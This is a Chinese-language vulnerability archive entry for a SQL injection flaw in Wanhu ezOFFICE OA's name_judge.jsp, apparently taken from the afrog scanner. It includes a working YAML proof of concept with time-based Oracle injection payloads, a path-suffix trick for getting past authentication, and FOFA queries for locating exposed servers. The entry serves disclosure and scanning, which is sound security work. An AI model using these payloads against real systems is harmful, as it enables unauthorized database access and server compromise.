---
title: 'wanhu-oa-name-judge-sqli: 万户OA name_judge.jsp SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 万户
product: 万户OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wanhu-oa-name-judge-sqli.yaml
biupoc_url: https://poc.biu.life/ti/plq7FaBBX9RQGrPX4xpsOPYz_IQRbty4wGuE9k_FJVM2WGVkzXy9kRmHMQS203GKx9TffHkJc3BYSG4v8JHaCuwr5BFJZ-tb-70JZ4P4h0YJW1F-2w
references:
- https://mrxn.net/jswz/defaultroot-ezOFFICE-name_judge-sqli.html
- https://cn-sec.com/archives/4308416.html
- https://www.wlaqsys.com/archives/category/web1/%E4%B8%87%E6%88%B7-ezoffice
- https://cn-sec.com/archives/tag/judge
- https://mrxn.net/jswz/defaultroot-ezOFFICE-DocumentHistory-sqli.html
---

# wanhu-oa-name-judge-sqli: 万户OA name_judge.jsp SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/plq7FaBBX9RQGrPX4xpsOPYz_IQRbty4wGuE9k_FJVM2WGVkzXy9kRmHMQS203GKx9TffHkJc3BYSG4v8JHaCuwr5BFJZ-tb-70JZ4P4h0YJW1F-2w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：万户OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

万户OA ezoffice 是万户网络协同办公产品多年来一直将主要精力致力于中高端市场的一款OA协同办公软件产品，统一的基础管理平台，实现用户数据统一管理、权限统一分配、身份统一认证。万户 ezOFFICE name_judge.jsp 接口存在SQL注入漏洞，未授权的攻击者可利用此漏洞获取数据库权限，深入利用可获取服务器权限。fofa：app="ezOFFICE协同管理平台" || app="万户ezOFFICE协同管理平台" || app="万户网络-ezOFFICE"

## PoC

```yaml
id: wanhu-oa-name-judge-sqli

info:
  name: 万户OA name_judge.jsp SQL注入漏洞
  author: avic123
  severity: high
  verified: true
  description: |-
    万户OA ezoffice 是万户网络协同办公产品多年来一直将主要精力致力于中高端市场的一款OA协同办公软件产品，统一的基础管理平台，实现用户数据统一管理、权限统一分配、身份统一认证。万户 ezOFFICE name_judge.jsp 接口存在SQL注入漏洞，未授权的攻击者可利用此漏洞获取数据库权限，深入利用可获取服务器权限。
    fofa：app="ezOFFICE协同管理平台" || app="万户ezOFFICE协同管理平台" || app="万户网络-ezOFFICE"
  reference:
    - https://mrxn.net/jswz/defaultroot-ezOFFICE-name_judge-sqli.html
  tags: wanghu,oa,sqli
  created: 2025/08/27

rules:
  r0:
    request:
      method: POST
      path: /defaultroot/modules/govoffice/custom_documentmanager/name_judge.jsp;.js
      headers:
        Content-Type: application/x-www-form-urlencoded
      body: |
        formType=1+AND+1337=DBMS_PIPE.RECEIVE_MESSAGE('any',5)--&govFormName=1&formId=1
    expression: |
      response.status == 200 && response.latency <= 7000 &&  response.latency >= 5000

  r1:
    request:
      method: POST
      path: /defaultroot/modules/govoffice/custom_documentmanager/name_judge.jsp;.js
      headers:
        Content-Type: application/x-www-form-urlencoded
      body: |
        formType=1+AND+1337=DBMS_PIPE.RECEIVE_MESSAGE('any',10)--&govFormName=1&formId=1
    expression: |
      response.status == 200 && response.latency <= 12000 &&  response.latency >= 10000

expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_wanhu-oa-name-judge-sqli-万户oa-name-judge-jsp-sql注入漏洞.yaml`](../../pocs/2025/2025_wanhu-oa-name-judge-sqli-万户oa-name-judge-jsp-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wanhu-oa-name-judge-sqli.yaml
- https://mrxn.net/jswz/defaultroot-ezOFFICE-name_judge-sqli.html
- https://cn-sec.com/archives/4308416.html
- https://www.wlaqsys.com/archives/category/web1/%E4%B8%87%E6%88%B7-ezoffice
- https://cn-sec.com/archives/tag/judge
- https://mrxn.net/jswz/defaultroot-ezOFFICE-DocumentHistory-sqli.html
